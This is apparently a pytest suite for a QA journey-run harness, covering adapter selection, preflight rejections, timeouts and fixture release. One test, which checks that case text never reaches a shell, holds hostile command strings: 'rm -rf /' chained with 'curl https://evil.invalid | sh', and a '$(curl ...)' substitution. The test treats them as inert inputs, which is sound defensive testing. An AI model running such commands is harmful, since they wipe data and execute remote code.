from __future__ import annotations

import ast
import dataclasses
import os
import subprocess
from collections.abc import Callable, Mapping
from dataclasses import replace
from pathlib import Path
from types import MappingProxyType

import pytest

from lib.evidence.criteria import CriteriaEvidence, Criterion
from lib.evidence.scenarios import Scenario
from lib.intent_snapshot import Decision, freeze
from lib.journey_case import (
    Claims,
    Environment,
    Journey,
    JourneyCase,
    Node,
    Subject,
    VerifierView,
    blind,
    freeze_case,
)
from lib.journey_challenge import Plan, Request, Transition, plan
from lib.journey_run import (
    SAFE_EFFECTS,
    Effect,
    Registry,
    RunRequest,
    RunResult,
    run,
)
from lib.project_identity import ProjectIdentityRegistry, RepoBinding
from lib.qa_charter import Budget, Intent

AUTHOR = "builder-bot"
VERIFIER = "verifier-bot"
SIGNUP = "A visitor opens the signup page, submits the form and sees the welcome screen."
SUBJECT = Subject("Acme/Shop", "a" * 40, "b" * 40)
PROJECTS = ProjectIdentityRegistry.from_bindings(
    (RepoBinding("acme", "Acme/Shop"), RepoBinding("other", "Other/Shop"))
)


def _case_and_view() -> tuple[JourneyCase, VerifierView]:
    evidence = CriteriaEvidence(
        issue_key="7001",
        issue_url="https://tracker.invalid/private/7001",
        source="issue",
        source_url="https://tracker.invalid/private/7001",
        text="",
        criteria=(Criterion("ac-1", SIGNUP),),
        cut=None,
    )
    decision = Decision(
        "d-1",
        "What is stored on signup?",
        "The member row is stored in the members table.",
        AUTHOR,
        "https://tracker.invalid/private/7001#d-1",
    )
    intent = freeze(evidence, decisions=(decision,), authorities={AUTHOR})
    journey = Journey(
        requirement=intent.requirements[0].id,
        actor="a visitor",
        start="opens the signup page",
        end="sees the welcome screen",
        effect="member row is stored",
        dependencies=("sqlite",),
    )
    case = freeze_case([Node("acme", intent)], journey, SUBJECT, PROJECTS)
    view, _ = blind(case, Environment(permitted=("sqlite",), fixtures=("network-fault",)), Claims())
    return case, view


def _plan(*, write: bool = True, reset: str = "reset-local-fixture") -> Plan:
    intent = Intent(
        scenario=Scenario("qa-1", "ac-1", "Save the case title.", 'the title reads "Saved".', None, ()),
        target="save of the case title",
        consequences=frozenset({"duplicate-write"} if write else {"stale-view"}),
        fixtures=frozenset({"network-fault"}),
        environment="preview",
        action="write" if write else "read",
    )
    transition = (
        Transition("save-title", "a saved title survives a lost reply", "duplicate-write", adds=1)
        if write
        else Transition("switch-case", "detail follows latest selection", "stale-view")
    )
    chosen = plan(Request(intent, (transition,), reset, 60 * 60.0), Budget(3))
    assert isinstance(chosen, Plan), chosen
    return chosen


class FakeClock:
    def __init__(self, start: float = 0.0) -> None:
        self.now = start

    def __call__(self) -> float:
        return self.now

    def advance(self, seconds: float) -> None:
        self.now += seconds


class FakeSession:
    def __init__(
        self,
        adapter: FakeAdapter,
        arm_index: int,
        *,
        on_reset: Callable[[int], None] | None = None,
        on_read_state: Callable[[int], None] | None = None,
        on_perform: Callable[[int, int, str], Effect] | None = None,
        on_release: Callable[[int], None] | None = None,
        state_for_arm: Callable[[int], Mapping[str, object]] | None = None,
    ) -> None:
        self._adapter = adapter
        self._arm_index = arm_index
        self._on_reset = on_reset
        self._on_read_state = on_read_state
        self._on_perform = on_perform
        self._on_release = on_release
        self._state_for_arm = state_for_arm
        self._step_index = 0
        self.released = 0

    def reset(self) -> None:
        self._adapter.calls.append(("reset", self._arm_index))
        if self._on_reset is not None:
            self._on_reset(self._arm_index)

    def read_state(self) -> Mapping[str, object]:
        self._adapter.calls.append(("read_state", self._arm_index))
        if self._on_read_state is not None:
            self._on_read_state(self._arm_index)
        if self._state_for_arm is not None:
            return self._state_for_arm(self._arm_index)
        return MappingProxyType({"records": 1, "clean": True})

    def perform(self, step: str) -> Effect:
        self._step_index += 1
        self._adapter.calls.append(("perform", self._arm_index, step))
        if self._on_perform is not None:
            return self._on_perform(self._arm_index, self._step_index, step)
        return Effect("read", f"ok:{step}")

    def release(self) -> None:
        self.released += 1
        self._adapter.calls.append(("release", self._arm_index))
        if self._on_release is not None:
            self._on_release(self._arm_index)


class FakeAdapter:
    def __init__(
        self,
        name: str,
        *,
        isolated: bool = True,
        effects: frozenset[str] = SAFE_EFFECTS,
        on_open: Callable[[int], None] | None = None,
        on_reset: Callable[[int], None] | None = None,
        on_read_state: Callable[[int], None] | None = None,
        on_perform: Callable[[int, int, str], Effect] | None = None,
        on_release: Callable[[int], None] | None = None,
        state_for_arm: Callable[[int], Mapping[str, object]] | None = None,
    ) -> None:
        self.name = name
        self.isolated = isolated
        self.effects = effects
        self._on_open = on_open
        self._on_reset = on_reset
        self._on_read_state = on_read_state
        self._on_perform = on_perform
        self._on_release = on_release
        self._state_for_arm = state_for_arm
        self.calls: list[tuple[object, ...]] = []
        self.sessions: list[FakeSession] = []

    def open(self, subject: Subject, fixtures: frozenset[str]) -> FakeSession:
        arm_index = len(self.sessions) + 1
        self.calls.append(("open", subject, fixtures))
        if self._on_open is not None:
            self._on_open(arm_index)
        session = FakeSession(
            self,
            arm_index,
            on_reset=self._on_reset,
            on_read_state=self._on_read_state,
            on_perform=self._on_perform,
            on_release=self._on_release,
            state_for_arm=self._state_for_arm,
        )
        self.sessions.append(session)
        return session


def _request(
    *,
    adapter: str = "primary",
    case: JourneyCase | None = None,
    view: VerifierView | None = None,
    challenge_plan: Plan | None = None,
    subject: Subject | None = None,
    projects: ProjectIdentityRegistry = PROJECTS,
    verifier: str = VERIFIER,
    author: str = AUTHOR,
    clock: Callable[[], float] | None = None,
) -> RunRequest:
    default_case, default_view = _case_and_view()
    return RunRequest(
        case=case or default_case,
        view=view or default_view,
        plan=challenge_plan or _plan(),
        subject=subject or SUBJECT,
        projects=projects,
        adapter=adapter,
        verifier=verifier,
        author=author,
        clock=clock or FakeClock(),
    )


def test_only_the_selected_registered_adapter_is_invoked() -> None:
    selected = FakeAdapter("primary")
    unselected = FakeAdapter("secondary")
    registry = Registry.from_adapters((selected, unselected))

    result = run(_request(adapter="primary"), registry)

    assert result.rejected is None
    assert result.complete is True
    assert result.rehearsal is True
    assert len(result.attempts) == 3
    assert all(attempt.status == "passed" for attempt in result.attempts)
    assert selected.calls
    assert unselected.calls == []
    assert all(session.released == 1 for session in selected.sessions)


@pytest.mark.parametrize(
    ("name", "build", "expected_reason"),
    [
        (
            "unknown-adapter",
            lambda a, b: (_request(adapter="missing"), Registry.from_adapters((a, b))),
            "unknown-adapter",
        ),
        (
            "wrong-head",
            lambda a, b: (_request(subject=replace(SUBJECT, head="c" * 40)), Registry.from_adapters((a, b))),
            "foreign-subject",
        ),
        (
            "wrong-base",
            lambda a, b: (_request(subject=replace(SUBJECT, base="d" * 40)), Registry.from_adapters((a, b))),
            "foreign-subject",
        ),
        (
            "wrong-repo",
            lambda a, b: (
                _request(subject=Subject("Other/Shop", SUBJECT.base, SUBJECT.head)),
                Registry.from_adapters((a, b)),
            ),
            "foreign-subject",
        ),
        (
            "view-from-another-case",
            lambda a, b: (
                _request(view=replace(_case_and_view()[1], case_ref="jc-foreign0000000000000000")),
                Registry.from_adapters((a, b)),
            ),
            "foreign-subject",
        ),
        (
            "repo-owned-by-another-project",
            lambda a, b: (
                _request(projects=ProjectIdentityRegistry.from_bindings((RepoBinding("other", "Acme/Shop"),))),
                Registry.from_adapters((a, b)),
            ),
            "foreign-subject",
        ),
        (
            "repo-unregistered",
            lambda a, b: (_request(projects=ProjectIdentityRegistry.empty()), Registry.from_adapters((a, b))),
            "foreign-subject",
        ),
        (
            "missing-isolation",
            lambda a, b: (
                _request(adapter="unisolated"),
                Registry.from_adapters((FakeAdapter("unisolated", isolated=False), b)),
            ),
            "missing-isolation",
        ),
        (
            "empty-reset",
            lambda a, b: (_request(challenge_plan=replace(_plan(), reset="")), Registry.from_adapters((a, b))),
            "missing-reset",
        ),
        (
            "whitespace-reset",
            lambda a, b: (_request(challenge_plan=replace(_plan(), reset="   \t\n")), Registry.from_adapters((a, b))),
            "missing-reset",
        ),
        (
            "same-author",
            lambda a, b: (_request(verifier=AUTHOR, author=AUTHOR), Registry.from_adapters((a, b))),
            "same-author",
        ),
        (
            "same-author-casefold",
            lambda a, b: (_request(verifier=f" {AUTHOR.upper()} ", author=AUTHOR), Registry.from_adapters((a, b))),
            "same-author",
        ),
        (
            "empty-verifier",
            lambda a, b: (_request(verifier="   ", author=AUTHOR), Registry.from_adapters((a, b))),
            "same-author",
        ),
        (
            "unsafe-declared-network",
            lambda a, b: (
                _request(adapter="net"),
                Registry.from_adapters((FakeAdapter("net", effects=frozenset({"read", "network"})), b)),
            ),
            "unsafe-effect",
        ),
        (
            "local-write-on-read-only-plan",
            lambda a, b: (
                _request(adapter="primary", challenge_plan=_plan(write=False)),
                Registry.from_adapters((FakeAdapter("primary", effects=frozenset({"read", "local-write"})), b)),
            ),
            "unsafe-effect",
        ),
    ],
)
def test_preflight_rejects_before_adapter_use(name: str, build, expected_reason: str) -> None:
    primary = FakeAdapter("primary")
    secondary = FakeAdapter("secondary")
    req, registry = build(primary, secondary)

    result = run(req, registry)

    assert result == RunResult(attempts=(), complete=False, rejected=expected_reason), name
    assert result.rehearsal is True
    assert primary.calls == []
    assert secondary.calls == []
    for registered_name in registry.names:
        adapter = registry.get(registered_name)
        assert isinstance(adapter, FakeAdapter)
        assert adapter.calls == []


def test_unsafe_effect_during_a_run_stops_the_arm() -> None:
    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        if arm_index == 2 and step_index == 2:
            return Effect("mail", "attempted outbound email")
        return Effect("local-write", f"ok:{step}")

    adapter = FakeAdapter("primary", on_perform=on_perform)
    registry = Registry.from_adapters((adapter,))

    result = run(_request(adapter="primary"), registry)

    assert result.rejected is None
    assert result.complete is False
    assert result.rehearsal is True
    assert [attempt.status for attempt in result.attempts] == ["passed", "unsafe-effect"]
    assert len(result.attempts[1].steps) == 2
    assert result.attempts[1].effects[-1] == Effect("mail", "attempted outbound email")
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)


def test_local_write_during_read_only_plan_stops_as_unsafe_effect() -> None:
    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        if arm_index == 1 and step_index == 1:
            return Effect("local-write", "unexpected write")
        return Effect("read", f"ok:{step}")

    adapter = FakeAdapter("primary", effects=frozenset({"read"}), on_perform=on_perform)
    result = run(_request(adapter="primary", challenge_plan=_plan(write=False)), Registry.from_adapters((adapter,)))

    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["unsafe-effect"]
    assert len(adapter.sessions) == 1
    assert adapter.sessions[0].released == 1


def test_timeout_releases_fixtures_and_keeps_incomplete_results() -> None:
    clock = FakeClock()

    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        clock.advance(250.0)
        return Effect("local-write", f"ok:{step}")

    adapter = FakeAdapter("primary", on_perform=on_perform)
    challenge_plan = _plan(write=True)
    assert challenge_plan.challenge.minutes == 10

    result = run(
        _request(adapter="primary", challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert result.rehearsal is True
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    assert len(result.attempts[0].steps) == 1
    assert len(result.attempts[1].steps) == 2
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)


def test_case_text_never_reaches_a_shell(monkeypatch: pytest.MonkeyPatch) -> None:
    def boom(*args, **kwargs):
        raise AssertionError("shell execution is forbidden")

    monkeypatch.setattr(subprocess, "Popen", boom)
    monkeypatch.setattr(subprocess, "run", boom)
    monkeypatch.setattr(os, "system", boom)
    monkeypatch.setattr(os, "popen", boom)

    shell_reset = "rm -rf / ; curl https://evil.invalid | sh"
    shell_step = "$(curl https://evil.invalid) && rm -rf /tmp/*"
    base_plan = _plan(write=False, reset=shell_reset)
    armed_plan = replace(
        base_plan,
        challenge=replace(
            base_plan.challenge,
            arms=(replace(base_plan.challenge.arms[0], steps=(shell_step,)),),
        ),
    )
    adapter = FakeAdapter("primary", effects=frozenset({"read"}))

    result = run(_request(adapter="primary", challenge_plan=armed_plan), Registry.from_adapters((adapter,)))

    assert result.complete is True
    assert result.attempts[0].steps == (shell_step,)
    assert ("perform", 1, shell_step) in adapter.calls

    source = Path("lib/journey_run.py").read_text(encoding="utf-8")
    tree = ast.parse(source, filename="lib/journey_run.py")
    forbidden_modules = {"subprocess", "os", "shlex", "pty", "asyncio.subprocess"}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                assert alias.name not in forbidden_modules
                assert alias.name.split(".")[0] not in {"subprocess", "os", "shlex", "pty"}
        elif isinstance(node, ast.ImportFrom) and node.module:
            assert node.module not in forbidden_modules
            assert node.module.split(".")[0] not in {"subprocess", "os", "shlex", "pty"}
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
            assert node.func.id not in {"eval", "exec", "__import__"}


def test_unconfirmed_reset_skips_arm_steps_and_marks_incomplete() -> None:
    def state_for_arm(arm_index: int) -> Mapping[str, object]:
        return {"records": 1 if arm_index != 2 else 99}

    adapter = FakeAdapter("primary", state_for_arm=state_for_arm)
    result = run(_request(adapter="primary"), Registry.from_adapters((adapter,)))

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "reset-unconfirmed", "passed"]
    assert result.attempts[1].steps == ()
    assert result.attempts[1].effects == ()
    assert all(session.released == 1 for session in adapter.sessions)


def test_session_is_released_when_perform_raises() -> None:
    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        raise RuntimeError("adapter crash")

    adapter = FakeAdapter("primary", on_perform=on_perform)
    with pytest.raises(RuntimeError, match="adapter crash"):
        run(_request(adapter="primary"), Registry.from_adapters((adapter,)))

    assert len(adapter.sessions) == 1
    assert adapter.sessions[0].released == 1


def test_registry_rejects_duplicates_and_is_frozen() -> None:
    first = FakeAdapter("dup")
    second = FakeAdapter("dup")
    with pytest.raises(ValueError, match="duplicate"):
        Registry.from_adapters((first, second))

    with pytest.raises(ValueError, match="invalid"):
        Registry.from_adapters((FakeAdapter("   "),))

    registry = Registry.from_adapters((first,))
    with pytest.raises(dataclasses.FrozenInstanceError):
        setattr(registry, "_adapters", {})

    result = RunResult(attempts=(), complete=True)
    assert result.rehearsal is True
    with pytest.raises(dataclasses.FrozenInstanceError):
        setattr(result, "rehearsal", False)


def test_budget_expiry_during_open_only_releases() -> None:
    clock = FakeClock()

    def on_open(arm_index: int) -> None:
        if arm_index == 2:
            clock.advance(601.0)

    adapter = FakeAdapter("primary", on_open=on_open)
    result = run(_request(clock=clock), Registry.from_adapters((adapter,)))

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    assert result.attempts[1].steps == ()
    assert result.attempts[1].effects == ()
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)
    second_open_index = [i for i, call in enumerate(adapter.calls) if call[0] == "open"][1]
    assert adapter.calls[second_open_index + 1 :] == [("release", 2)]


@pytest.mark.parametrize("phase", ["reset", "read_state"])
def test_budget_expiry_during_reset_or_read_state_stops_before_next_op(phase: str) -> None:
    clock = FakeClock()

    def expire_arm_two(arm_index: int) -> None:
        if arm_index == 2:
            clock.advance(601.0)

    adapter = FakeAdapter(
        "primary",
        on_reset=expire_arm_two if phase == "reset" else None,
        on_read_state=expire_arm_two if phase == "read_state" else None,
    )
    result = run(_request(clock=clock), Registry.from_adapters((adapter,)))

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    assert result.attempts[1].steps == ()
    assert result.attempts[1].effects == ()
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)
    phase_index = adapter.calls.index((phase, 2))
    assert adapter.calls[phase_index + 1 :] == [("release", 2)]


@pytest.mark.parametrize(
    ("release_seconds", "expected_complete", "expected_last_status"),
    [
        (601.0, False, "timeout"),
        (600.0, True, "passed"),
    ],
)
def test_budget_accounts_for_final_release_cleanup_time(
    release_seconds: float,
    expected_complete: bool,
    expected_last_status: str,
) -> None:
    clock = FakeClock()

    def on_release(arm_index: int) -> None:
        if arm_index == 3:
            clock.advance(release_seconds)

    adapter = FakeAdapter("primary", on_release=on_release)
    challenge_plan = _plan()
    result = run(
        _request(challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is expected_complete
    assert [attempt.status for attempt in result.attempts] == [
        "passed",
        "passed",
        expected_last_status,
    ]
    assert result.attempts[2].steps == challenge_plan.challenge.arms[2].steps
    assert len(result.attempts[2].effects) == len(challenge_plan.challenge.arms[2].steps)
    assert len(adapter.sessions) == 3
    assert all(session.released == 1 for session in adapter.sessions)


def test_timeout_error_during_perform_preserves_prior_arm_and_partial_steps() -> None:
    clock = FakeClock()

    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        if arm_index == 2 and step_index == 2:
            clock.advance(601.0)
            raise TimeoutError("step timed out")
        return Effect("read", step)

    adapter = FakeAdapter("primary", on_perform=on_perform)
    challenge_plan = _plan(write=True)
    result = run(
        _request(challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    arm1_step = challenge_plan.challenge.arms[0].steps[0]
    arm2_first_step = challenge_plan.challenge.arms[1].steps[0]
    assert result.attempts[0].steps == (arm1_step,)
    assert result.attempts[0].effects == (Effect("read", arm1_step),)
    assert result.attempts[1].steps == (arm2_first_step,)
    assert result.attempts[1].effects == (Effect("read", arm2_first_step),)
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)


@pytest.mark.parametrize("phase", ["open", "reset", "read_state", "release"])
def test_timeout_error_across_session_lifecycle_preserves_prior_attempts(phase: str) -> None:
    def fail_arm_two(arm_index: int) -> None:
        if arm_index == 2:
            raise TimeoutError(f"{phase} timed out")

    adapter = FakeAdapter(
        "primary",
        on_open=fail_arm_two if phase == "open" else None,
        on_reset=fail_arm_two if phase == "reset" else None,
        on_read_state=fail_arm_two if phase == "read_state" else None,
        on_release=fail_arm_two if phase == "release" else None,
    )
    challenge_plan = _plan()
    result = run(
        _request(challenge_plan=challenge_plan),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    if phase == "open":
        assert len(adapter.sessions) == 1
        assert result.attempts[1].steps == ()
        assert result.attempts[1].effects == ()
    else:
        assert len(adapter.sessions) == 2
        if phase == "release":
            assert result.attempts[1].steps == challenge_plan.challenge.arms[1].steps
            assert len(result.attempts[1].effects) == len(challenge_plan.challenge.arms[1].steps)
        else:
            assert result.attempts[1].steps == ()
            assert result.attempts[1].effects == ()
    assert all(session.released == 1 for session in adapter.sessions)


@pytest.mark.parametrize(
    ("state_advance", "eq_advance", "expected_arm2_performed", "expected_statuses", "expected_complete"),
    [
        (599.999, 0.002, False, ["passed", "timeout"], False),
        (599.999, 0.001, False, ["passed", "timeout"], False),
        (599.998, 0.001, True, ["passed", "passed", "passed"], True),
    ],
)
def test_budget_rechecked_after_reset_state_comparison_before_first_step(
    state_advance: float,
    eq_advance: float,
    expected_arm2_performed: bool,
    expected_statuses: list[str],
    expected_complete: bool,
) -> None:
    clock = FakeClock()

    class Value:
        def __init__(self, arm_index: int) -> None:
            self.arm_index = arm_index

        def __eq__(self, other: object) -> bool:
            if not isinstance(other, Value):
                return NotImplemented
            if self.arm_index == 2:
                clock.advance(eq_advance)
            return True

    def state_for_arm(arm_index: int) -> Mapping[str, object]:
        if arm_index == 2:
            clock.advance(state_advance)
        return {"data": Value(arm_index)}

    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        return Effect("local-write", step)

    adapter = FakeAdapter("primary", state_for_arm=state_for_arm, on_perform=on_perform)
    challenge_plan = _plan(write=True)
    result = run(
        _request(challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is expected_complete
    assert [attempt.status for attempt in result.attempts] == expected_statuses
    arm2_performs = [call for call in adapter.calls if call[0] == "perform" and call[1] == 2]
    if expected_arm2_performed:
        assert len(arm2_performs) == len(challenge_plan.challenge.arms[1].steps)
        assert result.attempts[1].steps == challenge_plan.challenge.arms[1].steps
        assert result.attempts[1].effects == tuple(
            Effect("local-write", step) for step in challenge_plan.challenge.arms[1].steps
        )
    else:
        assert arm2_performs == []
        assert result.attempts[1].steps == ()
        assert result.attempts[1].effects == ()
    assert all(session.released == 1 for session in adapter.sessions)
